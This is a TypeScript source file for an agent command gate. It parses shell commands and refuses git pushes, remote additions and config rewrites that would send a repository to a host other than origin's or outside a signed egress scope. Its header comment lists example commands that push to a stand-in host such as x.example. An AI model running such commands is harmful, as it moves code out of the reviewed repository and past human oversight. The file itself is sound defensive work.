/**
 * Git commands that send the repository to, or point a remote at, a host other than origin's.
 *
 * kit-research `uzi-dark-factory-vs-kit` measured `gate-bash` exit 0 on `git push
 * https://x.example/r.git feature`, `git remote set-url origin https://x.example/r.git`,
 * `git remote add x https://x.example/r.git` and `git config remote.origin.url https://x.example/r.git`
 * in a repository whose origin is `github.com`. A push of a feature branch is how an agent
 * delivers work (ADR-0012 allows it on purpose), but only to the place a person reviews it: the
 * host origin already names. Any other host is class 1 of ADR-0012, the repository leaving the box.
 *
 * Refused, unless the host is origin's host or is listed in the signed `[scope].egress` that
 * `gate-egress` reads (`exec-broker/profile-policy`):
 *   - `git push <url>` and `git push --repo=<url>`, and `git push <remote>` (or a push with no
 *     remote: `branch.<b>.pushRemote`, `remote.pushDefault`, `branch.<b>.remote`, else origin)
 *     where a configured push URL of that remote is on another host;
 *   - `git remote add <name> <url>` and `git remote set-url [--push|--add] <name> <url>`;
 *   - `git config [--local|--global|--file f|set] remote.<n>.url|pushurl <url>` and
 *     `url.<base>.insteadOf|pushInsteadOf <prefix>` (the host of `<base>`), and the same keys given
 *     to `git -c key=value`.
 *
 * The remotes are read from git's config files under the command's directory (the hook's cwd,
 * `cd`, `git -C`), without running git (`install-gate-push-target`), with `insteadOf` and
 * `pushInsteadOf` rewrites applied. A local path or a `file://` URL has no host and passes.
 *
 * With no origin there is nothing to compare: `git remote add origin <url>` (and
 * `git config remote.origin.url <url>`) passes, since it sets the pin, and every other host is
 * refused (fail-closed). A host kit cannot read (a word with `$` or a backtick, a remote helper
 * such as `ext::…`), a repository it cannot read, or a directory it cannot follow refuses a
 * remote other than origin.
 *
 * Read without execution, through the carriers in `gate-bash-carriers`.
 */
import { warnsOnly } from "./install-gate-script-rule.js";
import { readThroughCarriers } from "./gate-bash-carriers.js";
import { bin } from "./install-gate-hooks.js";
import {
  followCd,
  gitConfigAt,
  gitDirs,
  type GitConfigView,
  type PushDirs,
} from "./install-gate-push-target.js";
import { segmentWords } from "./install-gate-irreversible.js";
import { shellSegments } from "./install-gate-words.js";
import type { Refusal } from "./install-gate-next-step.js";

/** A host kit cannot read; never origin's and never in a scope. */
export const UNREAD_HOST = "?";

/** What one git command would point at or send to. */
interface Claim {
  /** The command as the refusal names it. */
  named: string;
  /** A remote name or a URL; undefined for a push that names no remote. */
  target?: string;
  /** `target` is always a URL (or a path), never a remote name. */
  url?: boolean;
  /** Sets origin's own URL: passes when the repository has no origin yet. */
  setsOrigin?: boolean;
  /** Read as a push: `pushInsteadOf` applies. */
  push?: boolean;
  /** The URL is a rewrite base (`url.<base>.insteadOf`): no rewrite applies to it. */
  raw?: boolean;
}

/** What was caught: the command, the host it reaches and origin's host. */
export interface RemotePinFinding {
  named: string;
  host: string;
  origin: string | null;
}

const normal = (host: string) =>
  host
    .toLowerCase()
    .replace(/^\[|\]$/g, "")
    .replace(/\.$/, "");

/** The host in a `scheme://` URL; "" for `file://`. */
function schemeHost(url: string): string {
  if (/^file:/i.test(url)) return "";
  try {
    const host = new URL(url).hostname;
    return host ? normal(host) : UNREAD_HOST;
  } catch {
    return UNREAD_HOST;
  }
}

/**
 * The host a git URL names: `https://h/…`, `ssh://u@h/…`, `u@h:path`, `h:path`. "" for a local path
 * or a `file://` URL; `UNREAD_HOST` when kit cannot read it.
 */
export function gitUrlHost(url: string): string {
  if (/[$`]/.test(url)) return UNREAD_HOST;
  const helper = /^[A-Za-z][A-Za-z0-9+.-]*::(.*)$/s.exec(url);
  if (helper) return helper[1]!.includes("://") ? gitUrlHost(helper[1]!) : UNREAD_HOST;
  if (/^[A-Za-z][A-Za-z0-9+.-]*:\/\//.test(url)) return schemeHost(url);
  // scp-like `[user@]host:path`: a colon before any slash. One letter is a Windows drive (`C:`).
  const scp = /^(?:[^@/:]+@)?(\[[^\]]+\]|[^:/]+):/.exec(url);
  return scp && !/^[A-Za-z]$/.test(scp[1]!) ? normal(scp[1]!) : "";
}

/** The longest `url.<base>.<kind>` prefix of `url`, rewritten to its base; null when none. */
function rewriteBy(url: string, config: Map<string, string[]>, kind: string): string | null {
  let best: { base: string; prefix: string } | null = null;
  for (const [key, prefixes] of config) {
    const m = /^url\.(.+)\.([a-z]+)$/s.exec(key);
    if (!m || m[2] !== kind) continue;
    for (const prefix of prefixes)
      if (url.startsWith(prefix) && (!best || prefix.length > best.prefix.length))
        best = { base: m[1]!, prefix };
  }
  return best ? best.base + url.slice(best.prefix.length) : null;
}

/** The URL git uses for `url`: `pushInsteadOf` first for a push, then `insteadOf`. */
function rewrite(url: string, config: Map<string, string[]>, push: boolean): string {
  return (
    (push ? rewriteBy(url, config, "pushinsteadof") : null) ??
    rewriteBy(url, config, "insteadof") ??
    url
  );
}

/** The URLs a push to the configured remote `name` sends to; [] when no such remote. */
function pushUrls(config: Map<string, string[]>, name: string): string[] {
  const explicit = config.get(`remote.${name}.pushurl`) ?? [];
  if (explicit.length > 0) return explicit.map((u) => rewrite(u, config, false));
  return (config.get(`remote.${name}.url`) ?? []).map((u) => rewrite(u, config, true));
}

/** origin's host, from its first fetch URL; null when the repository has no origin. */
function originHost(config: Map<string, string[]>): string | null {
  const url = config.get("remote.origin.url")?.[0];
  return url === undefined ? null : gitUrlHost(rewrite(url, config, false));
}

/** The remote a push with no remote argument goes to. */
function defaultRemote(view: GitConfigView): string {
  const at = (key: string) => view.config.get(key)?.at(-1);
  const b = view.branch;
  return (
    (b ? at(`branch.${b}.pushremote`) : undefined) ??
    at("remote.pushdefault") ??
    (b ? at(`branch.${b}.remote`) : undefined) ??
    "origin"
  );
}

/** The hosts a claim reaches from a repository whose config is `view`. */
function claimHosts(claim: Claim, view: GitConfigView): string[] {
  const { config } = view;
  const target = claim.target ?? defaultRemote(view);
  const remote = claim.url ? [] : pushUrls(config, target);
  if (remote.length > 0) return remote.map(gitUrlHost);
  if (claim.raw) return [gitUrlHost(target)];
  return [gitUrlHost(rewrite(target, config, claim.push === true))];
}

/** A word git may read as a remote name, not as a URL or a path. */
const remoteShaped = (word: string) => !/[:/\\]/.test(word) && !word.startsWith(".");

/** The first host `claim` reaches from `dir` that is neither origin's nor `allowed`, or null. */
function foreignHost(
  claim: Claim,
  dir: string | null,
  allowed: (host: string) => boolean,
): RemotePinFinding | null {
  const view = dir === null ? null : gitConfigAt(dir);
  if (view === null) return unreadRepoHost(claim, allowed);
  const origin = originHost(view.config);
  if (claim.setsOrigin && origin === null) return null;
  const host = claimHosts(claim, view).find(
    (h) => h !== "" && (h === UNREAD_HOST || (h !== origin && !allowed(h))),
  );
  return host === undefined ? null : { named: claim.named, host, origin };
}

/** A repository that cannot be read: only origin passes, and a URL is compared with nothing. */
function unreadRepoHost(claim: Claim, allowed: (host: string) => boolean): RemotePinFinding | null {
  if (claim.target === "origin" && !claim.url) return null;
  if (claim.target === undefined) return { named: claim.named, host: UNREAD_HOST, origin: null };
  const host = !claim.url && remoteShaped(claim.target) ? UNREAD_HOST : gitUrlHost(claim.target);
  return host && !allowed(host) ? { named: claim.named, host, origin: null } : null;
}

/** `remote.<n>.url|pushurl` or `url.<base>.insteadOf|pushInsteadOf` set to `value`, as a claim. */
function configClaim(key: string, value: string, named: string): Claim | null {
  const remote = /^remote\.(.+)\.(url|pushurl)$/is.exec(key);
  if (remote) {
    const setsOrigin = remote[1] === "origin" && remote[2]!.toLowerCase() === "url";
    return { named, target: value, url: true, setsOrigin };
  }
  const base = /^url\.(.+)\.(insteadof|pushinsteadof)$/is.exec(key);
  return base ? { named, target: base[1]!, url: true, raw: true } : null;
}

const PUSH_VALUE_OPTIONS = new Set(["--repo", "--receive-pack", "--exec", "-o", "--push-option"]);

/** `git push [options] [<repository> [<refspec>…]]`. */
function pushClaim(args: string[]): Claim {
  const positionals: string[] = [];
  let repo: string | undefined;
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (a === "--") {
      positionals.push(...args.slice(i + 1));
      break;
    }
    if (a.startsWith("--repo=")) repo = a.slice("--repo=".length);
    else if (a === "--repo") repo = args[i + 1];
    if (!a.startsWith("-")) positionals.push(a);
    else if (PUSH_VALUE_OPTIONS.has(a)) i++;
  }
  const target = positionals[0] ?? repo;
  return { named: target ? `git push ${target}` : "git push", target, push: true };
}

const REMOTE_VALUE_OPTIONS = new Set(["-t", "-m"]);

/** `git remote add <name> <url>`, `git remote set-url [--push|--add] <name> <url>`. */
function remoteClaim(args: string[]): Claim | null {
  const words: string[] = [];
  for (let i = 0; i < args.length; i++) {
    if (!args[i]!.startsWith("-")) words.push(args[i]!);
    else if (REMOTE_VALUE_OPTIONS.has(args[i]!)) i++;
  }
  const [sub, name, url] = words;
  if ((sub !== "add" && sub !== "set-url") || !name || url === undefined) return null;
  if (sub === "set-url" && args.includes("--delete")) return null;
  const named = `git remote ${sub} ${name} ${url}`;
  return { named, target: url, url: true, setsOrigin: sub === "add" && name === "origin" };
}

const CONFIG_VALUE_OPTIONS = new Set(["-f", "--file", "--blob", "--type", "--default"]);
const CONFIG_READS = /^(--get|--unset|--list|-l$|--rename-section|--remove-section|--edit|-e$)/;
const CONFIG_VERBS = new Set(["get", "unset", "list", "rename-section", "remove-section", "edit"]);

/** `git config [scope] [set] <key> <value>` (and `--add`, `--replace-all`). */
function configSetClaim(args: string[]): Claim | null {
  const words: string[] = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (CONFIG_READS.test(a)) return null;
    if (!a.startsWith("-")) words.push(a);
    else if (CONFIG_VALUE_OPTIONS.has(a)) i++;
  }
  if (CONFIG_VERBS.has(words[0] ?? "")) return null;
  const [key, value] = words[0] === "set" ? words.slice(1) : words;
  if (!key || value === undefined) return null;
  return configClaim(key, value, `git config ${key} ${value}`);
}

/** git's global options that take the next word as their value. */
const GLOBAL_VALUE_OPTIONS = new Set(["-C", "-c", "--git-dir", "--work-tree", "--config-env"]);

/** `git -c key=value` or `--config-env key=ENV` setting a remote URL or a rewrite. */
function globalClaim(option: string, value: string): Claim | null {
  if (option !== "-c" && option !== "--config-env") return null;
  const [key = "", ...rest] = value.split("=");
  const claim = configClaim(key, option === "-c" ? rest.join("=") : "$", `git ${option} ${value}`);
  return claim ? { ...claim, setsOrigin: false } : null;
}

const SUBCOMMAND_CLAIMS = new Map<string, (args: string[]) => Claim | null>([
  ["push", pushClaim],
  ["remote", remoteClaim],
  ["config", configSetClaim],
]);

/** Every claim one `git` command makes, with the global options before its subcommand. */
function gitClaims(args: string[]): { claims: Claim[]; globals: string[] } {
  const claims: Claim[] = [];
  let i = 0;
  for (; i < args.length && args[i]!.startsWith("-"); i++) {
    const claim = globalClaim(args[i]!, args[i + 1] ?? "");
    if (claim) claims.push(claim);
    if (GLOBAL_VALUE_OPTIONS.has(args[i]!)) i++;
  }
  const found = SUBCOMMAND_CLAIMS.get(args[i] ?? "")?.(args.slice(i + 1));
  if (found) claims.push(found);
  return { claims, globals: args.slice(0, i) };
}

/** The directories the command may run git in: `cwd`, then each `cd` at its top level. */
function commandDirs(command: string, cwd: string): PushDirs {
  const dirs: PushDirs = [cwd];
  for (const segment of shellSegments(command)) followCd(dirs, segmentWords(segment));
  return dirs;
}

/**
 * The first git command in `command` that reaches a host other than origin's and not `allowed`,
 * read from the repository under `cwd`, or null. Reads git config files; runs nothing.
 */
export function remotePinFinding(
  command: string,
  cwd: string,
  allowed: (host: string) => boolean,
): RemotePinFinding | null {
  const dirs = commandDirs(command, cwd);
  return readThroughCarriers(command, {
    isTarget: (word) => bin(word) === "git",
    read: (_head, args) => {
      const { claims, globals } = gitClaims(args);
      const where = gitDirs(globals, dirs) ?? dirs;
      for (const claim of claims)
        for (const dir of where) {
          const found = foreignHost(claim, dir, allowed);
          if (found && !warnsOnly(asRefusal(found))) return found;
        }
      return null;
    },
  });
}

const asRefusal = (found: RemotePinFinding): Refusal => ({
  reason: remotePinReason(found),
  refusal: "reaches a host other than origin's",
  ...(found.host === UNREAD_HOST ? { unread: true } : {}),
});

/** The hosts the project's signed `[scope].egress` allows; [] without a verified scope. */
async function signedEgressAllow(cwd: string): Promise<string[]> {
  const { profileBrokerPolicy } = await import("./exec-broker/profile-policy.js");
  const { policy } = await profileBrokerPolicy(cwd);
  return policy ? policy.egress.allow : [];
}

/** The refusal's reason. */
function remotePinReason(found: RemotePinFinding): string {
  const host = found.host === UNREAD_HOST ? "a host kit cannot read" : found.host;
  const origin =
    found.origin === null ? "the repository has no origin" : `origin is ${found.origin}`;
  return (
    `sends the repository to, or points git at, a host other than origin's: ${found.named} ` +
    `reaches ${host} (${origin}); a host not declared in the signed [scope].egress is the ` +
    "person's decision (fail-closed)"
  );
}

/**
 * The gate's refusal for `decideBashGate`. The signed scope is read only when a command reaches a
 * host other than origin's, so an ordinary push never loads the profile.
 */
export async function remotePinRefusal(
  heredocs: { command: string; expansions: string[] },
  cwd: string | undefined,
  loadAllow: (cwd: string) => Promise<string[]> = signedEgressAllow,
): Promise<Refusal | null> {
  if (cwd === undefined) return null;
  const texts = [heredocs.command, ...heredocs.expansions];
  const first = texts.map((t) => remotePinFinding(t, cwd, () => false)).find(Boolean);
  if (!first) return null;
  const allow = await loadAllow(cwd);
  const { checkEgress } = await import("./exec-broker/decisions.js");
  const inScope = (host: string) => host !== UNREAD_HOST && checkEgress(host, { allow }).ok;
  const found =
    allow.length === 0 ? first : texts.map((t) => remotePinFinding(t, cwd, inScope)).find(Boolean);
  return found ? asRefusal(found) : null;
}
